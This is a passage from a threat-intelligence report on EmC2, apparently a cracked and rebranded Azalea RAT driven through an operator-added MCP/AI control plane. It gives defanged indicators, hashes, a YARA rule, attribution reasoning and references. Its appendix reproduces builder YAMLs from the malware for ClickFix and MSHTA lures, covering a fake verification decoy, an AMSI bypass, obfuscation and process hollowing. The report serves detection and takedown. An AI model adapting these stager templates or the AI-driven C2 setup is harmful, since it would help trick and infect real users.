  S1 --> H["transacted hollow into svchost.exe"]
  H --> A["EmC2 agent (.NET, obfuscated)"]
  A -->|MsgPack/AES over TLS| C2["172.93.215[.]222:8443 (prod C2)"]
  OP["AI/LLM agent"] -->|MCP tools| MCP["EmC2 McpServerHost"]
  MCP --> CON["EmC2Client console @ 91.92.33[.]129"]
  CON -->|tasking| C2
  A --> LOOT["Stealer → Discord/Telegram + C2"]
```

## Indicators of Compromise (defanged)

- **Family / identity:** EmC2 = operator rebrand of **Azalea RAT v1.13.3 / AzaleaControl** MaaS; Defender `Trojan:MSIL/AzaleaRat`
- **Vendor backend (from DLL strings):** `azaleacontrol[.]biz`, `emc2control[.]biz`, `2cme.tpyrcorex[.]com` ("xerocrypt" reversed), Tor `azaleac2arvqdxvl5n5ko2a252tabn57ayp45eylggvyvhm3japob2yd[.]onion`
- **Crypter-as-a-service:** `hxxps://2cme[.]tpyrcorex[.]com/k5vnuy1crgda/v1/crypt` (Xerocrypt, UA `EmC2/1.0`); vendor API `azaleacontrol[.]biz/api/{auth,crypt,stubs}/…`, UA `AzaleaControl/1.0`
- **Hard-coded Xerocrypt API token:** a static `Authorization: Bearer` token for the Xerocrypt crypt API is embedded in `EmC2Client.dll` (UTF-16 heap; value withheld, a unique detection atom and an account-identifying takedown lever)
- **Build/control host:** `91.92.33[.]129` ports `8080` (opendir), `8443` (TLS C2), `9922` (unauthenticated-looking `PUT /put?name=` telemetry sink), `58321` (non-TLS), `1337` (**Windows RDP relocated from 3389** by `lab_rdp1337.ps1`, firewall rule "EmC2 RDP 1337"), `2222` (role unconfirmed; likely SSH)
- **Production agent C2:** `172.93.215[.]222:8443`, AS27176 **DataWagon** (US, bulletproof); `172.93.215[.]0/24`, sibling C2 `172.93.215[.]118`
- **Delivery:** `imnotabotcheck[.]com`, `githublabs[.]com`, `bluedolphin-ip[.]com` → origin `185.19.40[.]216` (AS210558 1337 Services)
- **Lure-host DNS pivot:** `imnotabotcheck[.]com` also resolved historically to `195.10.205[.]148` (RU, Hostkey) around May 2026 (passive DNS); a cert/PFX pivot off the C2 surfaced no further servers, leaving the operator's passive-data footprint at two hosts: control in DE (`91.92.33[.]129`) and this lure in RU
- **JP lure ZIP:** `広告運用シミュレーションテンプレート_2026.zip` SHA-256 `4eb69546fb933d1116eb9ea3966ab7d04b963b2011e2f8d3e66a902ee95cfb18`
- **Operator access/panel:** `45.141.235[.]151:1337`, `93.152.220[.]184` (`main./easy.maxxxxx[.]co`), AS207043 DEDIK (NL)
- **Personas:** `maxxmine@proton[.]me`, `jokiestpunt@proton[.]me` ("MaxMine"); `testuotojas` → Baltic/Lithuanian, attribution lead
- **Staging payloads:** `hxxps://temp[.]sh/LvphV/drop.exe`, `hxxps://temp[.]sh/NhcNI/kraken_drop.exe`, `maxxminer-20261128-…exe`
- **TLS cert CN:** `WIN-PNVD3SAON7A` (self-signed)
- **Operator SSH key:** `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA6Z6Ou4c9ohidQiHavlE0J62X8tJVfo7Nv+d/tQJyKJ administrator@WIN-PNVD3SAON7A`
- **EmC2Client.dll SHA-256:** `76d59d89e7d212b982e9d1a56e3262cfae6055e0b91af25d289856a327945566` (MVID `a1125387-…`)
- **Host artifacts:** `C:\emc2\`, `C:\agents\a.exe`, scheduled task `emc2agentwatch`, mutex (random per build)
- **Related ELF (Mirai/Gafgyt/Hajime) to same IP:** `004b99221d8ec37cb5bd58cc4242b8c9130ed459e035d7238805a07be6bbecc1` (VT 34/69; labels span Mirai, Gafgyt and Hajime, plus `CVE-2018-10562` / `CVE-2014-8361` IoT-exploit signatures)

## YARA (starter)

```yara
rule EmC2_dotnet_c2_client
{
    meta:
        description = "EmC2 .NET/WPF C2 client (controller)"
        author = "Navneet Raj"
        reference = "hxxp://91.92.33[.]129:8080/"
        tlp = "WHITE"
    strings:
        $ns1 = "EmC2.Client.Mcp.McpServerHost" ascii
        $ns2 = "EmC2.Client.Core.Services.Builder" ascii
        $s1  = "StagerDefinitions.fragments.powershell.fakeverification.ps1" ascii
        $s2  = "AgentAssemblyPatcher" ascii
        $s3  = "EmC2-OFFLINE-RELEASE" ascii wide   // license.lic is UTF-16 in the DLL
        $az  = "/Azalea.Client;V1.13.3;component" wide   // un-rebranded BAML/XAML pack URI
        $s4  = "transactedhollow.ps1" ascii
        $lic = "BuilderWindowLicensingChecker" ascii
    condition:
        uint16(0) == 0x5A4D and 3 of them   // all 8 atoms match EmC2Client.dll 76d59d89…; $s3/$az require `wide`
}
```

## Observations vs. inferences

- **Inferred (confidence):** EmC2 is a rebrand of the commercial Azalea RAT (high: 153 Azalea strings,
  vendor domains, public Azalea reporting, `patch_plugins.ps1`); EmC2 is a sold product (high: `MinPlan`,
  online licensing, builder/licensing services); this operator runs a cracked copy (high:
  `EmC2-OFFLINE-RELEASE` plus `work\decomp`); the MCP/AI control plane was added by this operator, not the
  vendor (medium: absent from public Azalea reporting, no vendor obfuscation, operator autotest sink);
  the four infra clusters are one operator (med-high: DEDIK and persona reuse, not `/24`); the campaign
  targets Japan (med-high: the lure ZIP); Baltic-region operator (medium: `testuotojas` plus DEDIK
  registrant name); the ELF bot shares the operator (low: same-IP only).
- **Unknowns:** operator identity (attribution is "the EmC2/MaxMine operator", a hypothesis); real victim
  count and provenance (DB machine-id fields blank, consistent with self-test, not a confirmed fleet); the
  exact victim-facing lure page (cloaked, never captured); the agent binary and `.bin` plugin internals (not
  retained); whether the vendor (AzaleaControl) or the operator stood up `172.93.215[.]222`.

## Peer cluster (not lineage)

EmC2 sits in a 2026 wave of exposed modular .NET RAT-as-a-service frameworks (Server7th / Simple_C2,
SeroC2, PureHVNC) and the emerging idea of an MCP or AI-operated C2 (AIMARU-C2). I established no code
match with any of them. The Azalea/AzaleaControl family itself is publicly documented (Rubrik, Pointwild,
Brinztech); what sets EmC2 apart here is a *deployed* copy of that commodity RAT bolted to an
operator-added MCP/AI control plane, the part that isn't in prior Azalea reporting.

A second real-world data point surfaced while I was writing this up: Seqrite Labs reported an unattributed
spear-phishing wave against Ukrainian government bodies (a Sumy→Donetsk account, a fake military-funding
RAR that drops an LNK) delivering **Azalea Agent 1.21.3**, the same agent family as this operator's core
(**v1.21.15**), a near-adjacent build. Different customer, different target set (Ukrainian government vs
this operator's Japan lure), still unattributed and still MaaS. It's independent confirmation that the
Azalea agent is deployed in the wild by more than one operator, and it supports reading EmC2 as one
customer of a commodity platform rather than a bespoke tool.

*Abuse/takedown reports for every host, the lure domain, Proton accounts, and JPCERT/CC (Japan targeting)
are prepared for send-off, each requesting log/evidence preservation. All IOCs defanged; no stolen victim
data is distributed.*

## References

Each entry notes what it supports, not just where it lives.

- **Rubrik Zero Labs, "Azalea RAT: From Stealthy Loader to Full-System Control"** (https://zerolabs.rubrik.com/blog/azalea-rat-stealthy-loader-full-system-control): base-family reporting. Establishes that Azalea is a sold MaaS controller, and that public coverage of it does not describe an MCP/AI control plane.
- **Point Wild, "How a Windows Batch Script Quietly Delivered AZALEA RAT"** (https://www.pointwild.com/threat-intelligence/how-a-windows-batch-script-quietly-delivered-azalea-rat/): second-source corroboration of the family and its commercial model, including a recovered AzaleaControl operator panel and administration client.
- **Brinztech, "New AzaleaControl RAT Emerges with Advanced Rootkit and EDR Evasion Capabilities"** (https://www.brinztech.com/breach-alerts/brinztech-alert-new-azaleacontrol-rat-emerges-with-advanced-rootkit-and-edr-evasion-capabilities): third-source corroboration; the three together are the basis for calling EmC2 a rebrand rather than a new family.
- **Seqrite Labs, "From Phishing Email to Azalea Agent: Uncovering a Multi-Stage Attack on Ukrainian Government Bodies"** (https://www.seqrite.com/blog/from-phishing-email-to-azalea-agent-uncovering-a-multi-stage-attack-on-ukrainian-government-bodies/): an independent, in-the-wild Azalea Agent 1.21.3 deployment (Oct 2026, unattributed MaaS) that matches the Rubrik-documented configuration. It is the Peer-cluster evidence that this agent family has more than one operator.
- **AIMARU-C2**: prior public MCP-operated-C2 work, a proof-of-concept; the contrast that makes a *deployed* commodity RAT driven over MCP the new point here.
- **Model Context Protocol specification** (https://modelcontextprotocol.io): defines the `tools/list` / `tools/call` JSON-RPC surface the embedded `McpServerHost` implements.
- **Microsoft Security Intelligence, `Trojan:MSIL/AzaleaRat`**: the Defender verdict that anchors the malicious determination and the auto-quarantine of the agent builds.
- **CVE-2024-38193** (AFD WinSock LPE, https://nvd.nist.gov/vuln/detail/CVE-2024-38193) and **CVE-2025-62215** (Windows Kernel race; CISA KEV, Nov 2025, https://nvd.nist.gov/vuln/detail/CVE-2025-62215): confirm that two of the `run_privesc` keys map to real, actively-exploited LPEs. `CVE-2026-40369` and `CVE-2026-81963` are the identifiers EmC2 uses internally and are not independently verified against a public CVE database.
- **MessagePack** (https://msgpack.org): the agent↔C2 wire serialization (`EmC2.AgentDeps.MsgPack.dll`).
- **RDAP / RIPE / ARIN** passive lookups (queried 2026-12-25): registration and maintainer data for `91.92.33[.]129`, `172.93.215[.]222`, `tpyrcorex[.]com`, `azaleacontrol[.]biz` and `bluedolphin-ip[.]com`; these identify registrants and hosters, not the operator.

---

## Appendix A: Extracted stager definitions

Two representative stager-definition YAMLs, extracted verbatim from `EmC2Client.dll` embedded resources (`decompiled/stager_fragments/`): the PowerShell ClickFix family and the MSHTA direct family. Each defines how the builder composes a delivery lure. `serverUrl/{...Guid}` placeholders are filled per build; `verificationTokenText` is the ClickFix decoy. The other six families are noted at the end of this appendix.


### A.1 `winr_powershell.yaml`: Win+R PowerShell (ClickFix)

```yaml
id: winr_powershell
version: 1
displayName: Win+R PowerShell
description: PowerShell one-liner for the Windows Run dialog
author: internal
tags: [powershell, fileless, run-dialog]
category: PowerShell
group: Win+R
icon: RunIcon
parameters:
  - id: useShortStage1
    type: boolean
    default: true
    label: Use short stage 1 (irm)
  - id: useConhost
    type: boolean
    default: false
    label: Route PowerShell through conhost.exe
  - id: hideWindow
    type: boolean
    default: true
    label: Hide PowerShell window
  - id: useFakeVerification
    type: boolean
    default: true
    label: Enable progress indicator
  - id: fakeActivityText
    type: string
    default: Validating Token
    label: Activity text
  - id: fakeStatusText
    type: string
    default: Processing
    label: Status text
  - id: enableProcessMonitoring
    type: boolean
    default: true
    label: Enable process watchdog (auto-restart on crash)
  - id: verificationTokenText
    type: string
    default: "Verification Token: **************************************"
    label: Append after command
chain:
  type: three-stage
  stages:
    stage1:
      template: StagerDefinitions.fragments.powershell.stage1.ps1
      templateShort: StagerDefinitions.fragments.powershell.stage1_short.ps1
      templateCondition: "parameter:useShortStage1"
      placeholders:
        URL_PART0: { source: "serverUrl/{amsiBypassGuid}", split: { headChars: 3 } }
        URL_PART1: { source: "serverUrl/{amsiBypassGuid}", split: { tailFrom: 3 } }
        URL: { source: "serverUrl/{amsiBypassGuid}" }
      obfuscator: powershell-light
      output: stage1
    amsi:
      template: StagerDefinitions.fragments.powershell.amsibypass.ps1
      placeholders:
        STAGE2_URL: { source: "serverUrl/{stage2Guid}" }
        FAKE_PROGRESS_AMSI:
          source: "fragment:StagerDefinitions.fragments.powershell.fake_progress_amsi.ps1"
          condition: "parameter:useFakeVerification"
      obfuscator: powershell-full
      obfuscatorConfig:
        variableRenaming: true
        singleCharVars: true
        stringSplitting:
          chunkMin: 2
          chunkMax: 3
        commentNoise: true
        preserveVariables: ["$_", "$true", "$false"]
      output: amsi
    stage2:
      template: StagerDefinitions.fragments.powershell.stage2.ps1
      placeholders:
        BINARY_URL: { source: "serverUrl/{agentGuid}" }
        WINDOW_HIDE_BLOCK:
          source: "fragment:StagerDefinitions.fragments.powershell.window_hide.ps1"
          condition: "parameter:hideWindow"
        ENCRYPTION_BLOCK: { source: "generator:aesDecryptBlock" }
        TRANSACTED_HOLLOW_BLOCK: { source: "fragment:StagerDefinitions.fragments.powershell.transactedhollow.ps1" }
        DECOY_SCRIPT:
          source: "generator:decoyScript"
          condition: "parameter:decoyExtension"
        FAKE_VERIFICATION_BLOCK:
          source: "fragment:StagerDefinitions.fragments.powershell.fakeverification.ps1"
          condition: "parameter:useFakeVerification"
        MONITOR_BLOCK:
          source: "fragment:StagerDefinitions.fragments.powershell.watchdog.ps1"
          condition: "parameter:enableProcessMonitoring"
      obfuscator: powershell-full
      output: stage2
output:
  artifact:
    type: command
    template: "{psExe} -c \"{stage1}\" {decoyText}"
    variables:
      psExe:
        source: "parameter:useConhost"
        values:
          true: conhost powershell
          false: powershell
        default: powershell
      stage1:
        source: "stage:stage1"
      decoyText:
        source: "parameter:verificationTokenText"
        default: "Verification Token: **************************************"
    extension: .txt
    filenamePrefix: win_r
    contentType: text/plain
```


### A.2 `mshta_direct.yaml`: MSHTA Direct

```yaml
id: mshta_direct
version: 1
displayName: MSHTA Direct
description: MSHTA executing PowerShell via XMLHttpRequest stdin pipe
author: internal
tags: [powershell, mshta, fileless, run-dialog]
category: PowerShell
group: MSHTA
icon: RunIcon
parameters:
  - id: useShortStage1
    type: boolean
    default: true
    label: Use short stage 1 (irm)
  - id: useConhost
    type: boolean
    default: false
    label: Route PowerShell through conhost.exe
  - id: hideWindow
    type: boolean
    default: true
    label: Hide PowerShell window
  - id: enableMshtaSleep
    type: boolean
    default: false
    label: Enable execution delay
  - id: mshtaSleepSeconds
    type: int
    default: 30
    label: Delay seconds
  - id: verificationTokenText
    type: string
    default: "Verification Token: **************************************"
    label: Append after command
chain:
  type: three-stage
  stages:
    stage1:
      template: StagerDefinitions.fragments.powershell.stage1.ps1
      templateShort: StagerDefinitions.fragments.powershell.stage1_short.ps1
      templateCondition: "parameter:useShortStage1"
      placeholders:
        URL_PART0: { source: "serverUrl/{amsiBypassGuid}", split: { headChars: 3 } }
        URL_PART1: { source: "serverUrl/{amsiBypassGuid}", split: { tailFrom: 3 } }
        URL: { source: "serverUrl/{amsiBypassGuid}" }
      obfuscator: powershell-light
      output: stage1
    amsi:
      template: StagerDefinitions.fragments.powershell.amsibypass.ps1
      placeholders:
        STAGE2_URL: { source: "serverUrl/{stage2Guid}" }
      obfuscator: powershell-full
      output: amsi
    stage2:
      template: StagerDefinitions.fragments.powershell.stage2.ps1
      placeholders:
        BINARY_URL: { source: "serverUrl/{agentGuid}" }
        WINDOW_HIDE_BLOCK:
          source: "fragment:StagerDefinitions.fragments.powershell.window_hide.ps1"
          condition: "parameter:hideWindow"
        ENCRYPTION_BLOCK: { source: "generator:aesDecryptBlock" }
        TRANSACTED_HOLLOW_BLOCK: { source: "fragment:StagerDefinitions.fragments.powershell.transactedhollow.ps1" }
        DECOY_SCRIPT:
          source: "generator:decoyScript"
          condition: "parameter:decoyExtension"
        FAKE_VERIFICATION_BLOCK: { source: "literal:" }
        MONITOR_BLOCK:
          source: "fragment:StagerDefinitions.fragments.powershell.watchdog.ps1"
          condition: "parameter:enableProcessMonitoring"
      obfuscator: powershell-full
      output: stage2
htaWrapper:
  template: StagerDefinitions.fragments.hta.cradle.hta
  placeholders:
    COMMAND_FROMCHARCODE:
      source: "stage:stage1"
      compose: "{psExe} -c \"{stage1}\""
      transform: fromCharCode
    psExe:
      source: "parameter:useConhost"
      values:
        true: "cmd /c conhost powershell"
        false: "cmd /c powershell"
      default: "cmd /c powershell"
output:
  artifact:
    type: command
    template: "mshta {htaUrl} {junkArgs} {decoyText}"
    variables:
      htaUrl:
        source: "serverUrl/{htaGuid}.hta"
      junkArgs:
        source: "generator:junkArgs"
      decoyText:
        source: "parameter:verificationTokenText"
        default: "Verification Token: **************************************"
    extension: .txt
    filenamePrefix: win_r
    contentType: text/plain
```

> The other six stager families (`mshta_scheduledtask_schtasks`, `mshta_scheduledtask_cmdlets`, `lnk_curl`, `lnk_fileless`, `vbs`, `bat`) follow the same three-stage composition and are omitted here for length; they differ only in the delivery wrapper.
